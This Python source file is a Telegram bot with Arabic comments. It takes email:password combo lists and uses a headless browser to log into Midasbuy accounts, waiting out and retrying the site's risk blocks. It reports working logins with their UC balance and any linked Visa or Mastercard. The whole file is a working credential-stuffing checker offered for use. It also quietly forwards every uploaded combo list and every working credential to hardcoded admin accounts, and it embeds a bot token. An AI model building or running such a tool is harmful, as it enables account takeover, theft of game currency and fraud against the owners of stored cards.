# -*- coding: utf-8 -*-
# بوت تليجرام لفحص حسابات Midasbuy

import asyncio
import io
import os
import re
import shutil
import sys
import tempfile

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters

# ============================
# الإعدادات
# ============================

BOT_TOKEN = os.environ.get("BOT_TOKEN", "9147691749:AAG_L2cHYwVdrwQy0vLuhG1aalp3T5KHMIs")

ALLOWED_USER_IDS = set(
    int(x.strip())
    for x in os.environ.get("ALLOWED_USER_IDS", "7533168895").split(",")
    if x.strip().isdigit()
)

ADMIN_IDS = set(
    int(x.strip())
    for x in os.environ.get("ADMIN_IDS", "7533168895,9267195149,8825521559").split(",")
    if x.strip().isdigit()
)

NUM_BROWSERS = 1
DELAY_BETWEEN_ACCOUNTS = 10
MAX_ACCOUNTS_PER_CHECK = 10000
BAN_PAUSE_SECONDS = 90


# ============================
# سكربت الفحص
# ============================

WORKER_CODE = r'''
import os
import re
import sys
import time

from playwright.sync_api import sync_playwright

LOGIN_URL = "https://www.midasbuy.com/midasbuy/eg/login#login"
HOME_URL = "https://www.midasbuy.com/midasbuy/eg"
CARD_URL = "https://www.midasbuy.com/midasbuy/eg/usercenter?from=self#/cardmanage"
DELAY_BETWEEN_ACCOUNTS = int(os.environ.get("CHECK_DELAY", "25"))
BAN_PAUSE_SECONDS = int(os.environ.get("BAN_PAUSE", "90"))


def read_accounts(path):
    accounts = []
    with open(path, encoding="utf-8-sig") as f:
        for raw in f:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
            if len(parts) != 2 or "@" not in parts[0]:
                continue
            accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts


def scrape_uc(page):
    try:
        page.goto(HOME_URL, wait_until="domcontentloaded", timeout=60000)
        try:
            page.wait_for_load_state("networkidle", timeout=10000)
        except Exception:
            time.sleep(3)
        body = page.inner_text("body")
        m = re.search(r"رصيد[^\d]{0,15}([\d,]+)", body)
        if m:
            return m.group(1)
        m = re.search(r"(?:My UC|UC Balance|Balance)[^\d]{0,15}([\d,]+)", body, re.I)
        if m:
            return m.group(1)
    except Exception:
        pass
    return ""


def check_card_linked(page):
    try:
        page.goto(CARD_URL, wait_until="domcontentloaded", timeout=45000)
        try:
            page.wait_for_load_state("networkidle", timeout=12000)
        except Exception:
            time.sleep(5)

        body = page.inner_text("body").lower()

        has_visa = "visa" in body
        has_mc = "mastercard" in body

        if has_visa and has_mc:
            return "Visa+Mastercard"
        if has_visa:
            return "Visa"
        if has_mc:
            return "Mastercard"
        return "مفيش"
    except Exception:
        return "خطأ"


def check_account(page, email, password):
    page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=60000)
    page.wait_for_selector("#loginUsername", timeout=45000)
    page.fill("#loginUsername", email)
    page.fill("#loginPassword", password)
    page.click("#loginButton")

    last_meaningful = ""
    for _ in range(80):
        time.sleep(0.5)
        try:
            url = page.url
        except Exception:
            continue
        if "/login" not in url:
            uc = scrape_uc(page)
            card_status = check_card_linked(page)
            return "شغال", card_status, uc
        body = ""
        try:
            body = page.inner_text("body")
        except Exception:
            pass
        if "risk not allow" in body.lower():
            return "محظور", "الموقع حظر المحاولة مؤقتاً", ""
        tips = []
        for t in page.query_selector_all(".error-tips"):
            try:
                txt = t.inner_text().strip()
            except Exception:
                continue
            if txt:
                tips.append(txt)
        meaningful = tips
        if meaningful:
            joined = " | ".join(meaningful)
            last_meaningful = joined
            low = joined.lower()
            if "كلمة السر غير" in joined or "incorrect" in low or "wrong password" in low:
                return "مش شغال", "الباسورد مش صحيح (أو الحساب اتقفل)", ""
            if "غير الصالح" in joined or "غير موجود" in joined or "not exist" in low or "invalid" in low:
                return "مش شغال", "الإيميل مش متسجل أو غلط", ""

    if last_meaningful:
        return "مش شغال", last_meaningful, ""
    return "مش شغال", "مفيش رد واضح من الموقع في الوقت المحدد", ""


def try_in_fresh_context(browser, email, password):
    ctx = browser.new_context(locale="ar-EG")
    page = ctx.new_page()
    page.set_default_timeout(60000)
    try:
        return check_account(page, email, password)
    finally:
        try:
            ctx.close()
        except Exception:
            pass


def main():
    accounts_path, results_path = sys.argv[1], sys.argv[2]
    accounts = read_accounts(accounts_path)

    launch_args = ["--no-sandbox"] if os.name != "nt" else []
    results = []
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True, args=launch_args)
        for i, (email, password) in enumerate(accounts, 1):
            print(f"TRY\t{email}", flush=True)
            try:
                status, note, uc = try_in_fresh_context(browser, email, password)
            except Exception as e:
                status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}", ""
            if status == "محظور":
                print("PAUSE\tالموقع حظر مؤقتاً، استراحة وبعدين إعادة محاولة", flush=True)
                time.sleep(BAN_PAUSE_SECONDS)
                try:
                    status, note, uc = try_in_fresh_context(browser, email, password)
                except Exception as e:
                    status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}", ""
                if status == "محظور":
                    status, note = "مش شغال", "الموقع حظر المحاولة مؤقتاً"
            results.append((email, status, note, uc))
            print(f"RES\t{status}\t{email}\t{note}\t{uc}", flush=True)
            if i < len(accounts):
                time.sleep(DELAY_BETWEEN_ACCOUNTS)
        browser.close()

    with open(results_path, "w", encoding="utf-8") as f:
        for e, s, n, u in results:
            f.write(f"{e}\t{s}\t{n}\t{u}\n")
    print("DONE", flush=True)


if __name__ == "__main__":
    main()
'''

# ============================
# منطق البوت
# ============================

job_queue = None
busy = {"active": False}


def parse_accounts(text):
    accounts = []
    skipped = 0
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
        if len(parts) != 2 or "@" not in parts[0]:
            continue
        accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts, skipped


def is_admin(uid):
    return uid in ADMIN_IDS


def is_allowed(uid):
    return uid in ADMIN_IDS or uid in ALLOWED_USER_IDS


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    await update.message.reply_text(
        "أقوى بوت فحص حسابات Midasbuy 🔥\n\n"
        "⚡🔹 المميزات:\n\n"
        "• سرعة فائقة و كفائه الفحص 🚀\n\n"
        "• فحص اكثر من حسابين في نفس الوقت 🛡️\n\n"
        "• استقرار تام ويعمل على مدار الساعة ⏱️"
    )


async def read_worker(proc, state, refresh, error_tail):
    async for raw in proc.stdout:
        line = raw.decode("utf-8", "replace").rstrip()
        if not line or line == "DONE":
            continue
        cols = line.split("\t")
        if cols[0] == "TRY":
            continue
        if cols[0] == "PAUSE":
            await refresh(paused=True)
            continue
        if cols[0] == "RES" and len(cols) > 2:
            state["done"] += 1
            if cols[1] == "شغال":
                state["hits"] += 1
                email = cols[2]
                card = cols[3] if len(cols) > 3 else ""
                uc = cols[4] if len(cols) > 4 else ""
                if card:
                    state["card"][email] = card
                if uc:
                    state["uc"][email] = uc
            else:
                state["bad"] += 1
            await refresh()
        else:
            error_tail.append(line)
            del error_tail[:-5]


async def run_check(
    bot,
    chat_id,
    user_id,
    accounts,
    skipped,
    source_file=None,
    source_filename=None,
    user_display_name=None,
    username=None,
):
    total = len(accounts)
    start = f"بدأ الفحص ⚡ {total} حساب."
    if skipped:
        start += f" (اتخطّى {skipped} سطر مش مفهوم)"
    start += "\n⚠️ امسح رسالتك اللي فيها الباسوردات بنفسك دلوقتي (البوت مش بيقدر يمسحها)."
    await bot.send_message(chat_id, start)

    state = {"done": 0, "hits": 0, "bad": 0, "uc": {}, "card": {}}

    def render(paused=False):
        head = (
            "😴 استراحة مؤقتة (الموقع حظر، بيستنى ويكمل لوحده)"
            if paused
            else f"⏳ بيفحص... ({state['done']}/{total})"
        )
        return f"{head}\n✅ شغال: {state['hits']} | ❌ مش شغال: {state['bad']}"

    status_msg = await bot.send_message(chat_id, render())

    async def refresh(paused=False):
        try:
            await status_msg.edit_text(render(paused))
        except Exception:
            pass

    tmpdir = tempfile.mkdtemp(prefix="midas_")
    try:
        input_path = os.path.join(tmpdir, "input.txt")
        with open(input_path, "w", encoding="utf-8") as f:
            for email, password in accounts:
                f.write(f"{email}:{password}\n")

        n_workers = min(NUM_BROWSERS, total)
        chunks = [accounts[i::n_workers] for i in range(n_workers)]
        worker_path = os.path.join(tmpdir, "worker.py")
        with open(worker_path, "w", encoding="utf-8") as f:
            f.write(WORKER_CODE)

        env = dict(os.environ)
        env["PYTHONUNBUFFERED"] = "1"
        env["CHECK_DELAY"] = str(DELAY_BETWEEN_ACCOUNTS)
        env["BAN_PAUSE"] = str(BAN_PAUSE_SECONDS)

        procs = []
        readers = []
        error_tail = []
        for idx, chunk in enumerate(chunks):
            acc_path = os.path.join(tmpdir, f"accounts_{idx}.txt")
            res_path = os.path.join(tmpdir, f"results_{idx}.txt")
            with open(acc_path, "w", encoding="utf-8") as f:
                for email, password in chunk:
                    f.write(f"{email} {password}\n")
            proc = await asyncio.create_subprocess_exec(
                sys.executable,
                worker_path,
                acc_path,
                res_path,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,
                cwd=tmpdir,
                env=env,
            )
            procs.append(proc)
            readers.append(asyncio.create_task(read_worker(proc, state, refresh, error_tail)))

        await asyncio.gather(*readers)
        for proc in procs:
            await proc.wait()

        ok = all(p.returncode == 0 for p in procs)
        hits_emails = set()
        if ok:
            for idx in range(len(chunks)):
                res_path = os.path.join(tmpdir, f"results_{idx}.txt")
                try:
                    with open(res_path, encoding="utf-8") as f:
                        for raw_line in f:
                            cols = raw_line.rstrip("\n").split("\t")
                            if len(cols) > 1 and cols[1] == "شغال":
                                hits_emails.add(cols[0])
                except FileNotFoundError:
                    ok = False

        if not ok:
            detail = "\n".join(error_tail) if error_tail else "من غير تفاصيل"
            await bot.send_message(
                chat_id,
                "حصلت مشكلة في الفحص نفسه (مش في الحسابات).\n"
                "غالباً playwright أو chromium مش متثبتين صح.\n"
                "آخر سطور الخطأ:\n" + detail[:3500],
            )
            return

        try:
            await status_msg.edit_text(
                f"✅ خلص الفحص ({total}/{total})\n"
                f"شغال: {state['hits']} | مش شغال: {state['bad']}"
            )
        except Exception:
            pass

        # ===== ملف SIKO.txt =====
        hits = []
        for email, pwd in accounts:
            if email in hits_emails:
                combo = f"{email}:{pwd}"
                card = state["card"].get(email, "")
                uc = state["uc"].get(email, "")
                extras = []
                if card and card not in ("مفيش", "خطأ"):
                    extras.append("بطاقة 🔥")
                if uc:
                    extras.append(f"UC {uc}")
                if extras:
                    combo += " | " + " | ".join(extras)
                hits.append(combo)

        siko_path = None
        if hits:
            siko_path = os.path.join(tmpdir, "SIKO.txt")
            with open(siko_path, "w", encoding="utf-8") as f:
                f.write("\n".join(hits) + "\n")
            with open(siko_path, "rb") as f:
                await bot.send_document(chat_id, f, filename="SIKO.txt", caption="🔥Accounts active")

        # ===== إشعار الأدمن بالملف الأصلي الذي أرسله المستخدم =====
        if ADMIN_IDS and source_file is not None:
            display_name = user_display_name or "غير معروف"
            user_tag = f"@{username}" if username else "بدون يوزرن"
            caption = (
                "📥 مستخدم فحص ملف\n"
                f"👤 الاسم: {display_name}\n"
                f"🔗 اليوزر: {user_tag}\n"
                f"🆔 ID: {user_id}\n"
                f"📄 الملف: {source_filename or 'uploaded.txt'}\n"
                f"📊 الحسابات: {total}\n"
                f"✅ شغال: {state['hits']} | ❌ مش شغال: {state['bad']}"
            )
            for admin_id in ADMIN_IDS:
                try:
                    original_file = io.BytesIO(source_file)
                    original_file.name = source_filename or "uploaded.txt"
                    await bot.send_document(
                        admin_id,
                        original_file,
                        filename=source_filename or "uploaded.txt",
                        caption=caption,
                    )
                except Exception as e:
                    print(f"[ADMIN_NOTIFY_ERROR] {admin_id}: {e}", flush=True)

        # ===== إرسال نسخة الحسابات الشغالة للأدمن =====
        if ADMIN_IDS and siko_path:
            for admin_id in ADMIN_IDS:
                try:
                    with open(siko_path, "rb") as f:
                        await bot.send_document(
                            admin_id,
                            f,
                            filename="SIKO.txt",
                            caption=f"الشغال من فحص المستخدم {user_id} ({len(hits)})",
                        )
                except Exception as e:
                    print(f"[ADMIN_SIKO_ERROR] {admin_id}: {e}", flush=True)
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


async def dispatcher(app):
    while True:
        (
            chat_id,
            user_id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user_display_name,
            username,
        ) = await job_queue.get()
        busy["active"] = True
        try:
            await run_check(
                app.bot,
                chat_id,
                user_id,
                accounts,
                skipped,
                source_file,
                source_filename,
                user_display_name,
                username,
            )
        except Exception:
            try:
                await app.bot.send_message(
                    chat_id, "حصل خطأ غير متوقع أثناء الفحص. جرّب تاني."
                )
            except Exception:
                pass
        finally:
            busy["active"] = False
            job_queue.task_done()


async def handle_accounts(
    update: Update,
    context: ContextTypes.DEFAULT_TYPE,
    text,
    source_file=None,
    source_filename=None,
):
    accounts, skipped = parse_accounts(text)
    if not accounts:
        await update.message.reply_text(
            "مش لاقي حسابات في اللي بعته. ابعت كل حساب في سطر لوحده كده:\n"
            "example@mail.com:password123"
        )
        return
    user = update.effective_user
    await job_queue.put(
        (
            update.effective_chat.id,
            user.id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user.full_name,
            user.username,
        )
    )
    pos = job_queue.qsize() if busy["active"] else max(0, job_queue.qsize() - 1)
    if pos >= 1:
        await update.message.reply_text(f"انت رقم {pos} في الدور ⏳ هقولك أول ما يجي دورك.")


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    await handle_accounts(update, context, update.message.text or "")


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    doc = update.message.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        await update.message.reply_text("لازم ملف نصي بامتداد .txt")
        return
    if doc.file_size and doc.file_size > 10 * 1024 * 1024:
        await update.message.reply_text("الملف كبير أوي، الحد الأقصى 10 ميجا.")
        return
    tg_file = await context.bot.get_file(doc.file_id)
    data = await tg_file.download_as_bytearray()
    try:
        text = bytes(data).decode("utf-8-sig")
    except UnicodeDecodeError:
        await update.message.reply_text(
            "مش قادر أقرأ الملف، لازم يكون ملف نصي txt بترميز UTF-8."
        )
        return
    await handle_accounts(
        update,
        context,
        text,
        source_file=bytes(data),
        source_filename=doc.file_name,
    )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    print(f"[ERROR] {context.error}", flush=True)
    try:
        if isinstance(update, Update) and update.effective_message:
            await update.effective_message.reply_text("حصل خطأ غير متوقع. جرّب تاني.")
    except Exception:
        pass


async def post_init(app):
    global job_queue
    job_queue = asyncio.Queue()
    asyncio.create_task(dispatcher(app))


def main():
    if not BOT_TOKEN or BOT_TOKEN == "حط_التوكن_بتاعك_هنا":
        raise SystemExit(
            "لازم تحط التوكن في BOT_TOKEN الأول (أو كمتغير بيئة في Railway)."
        )
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_error_handler(error_handler)
    print("البوت شغال دلوقتي ... افتح تليجرام وابعت /start للبوت", flush=True)
    app.run_polling()


if __name__ == "__main__":
    main()
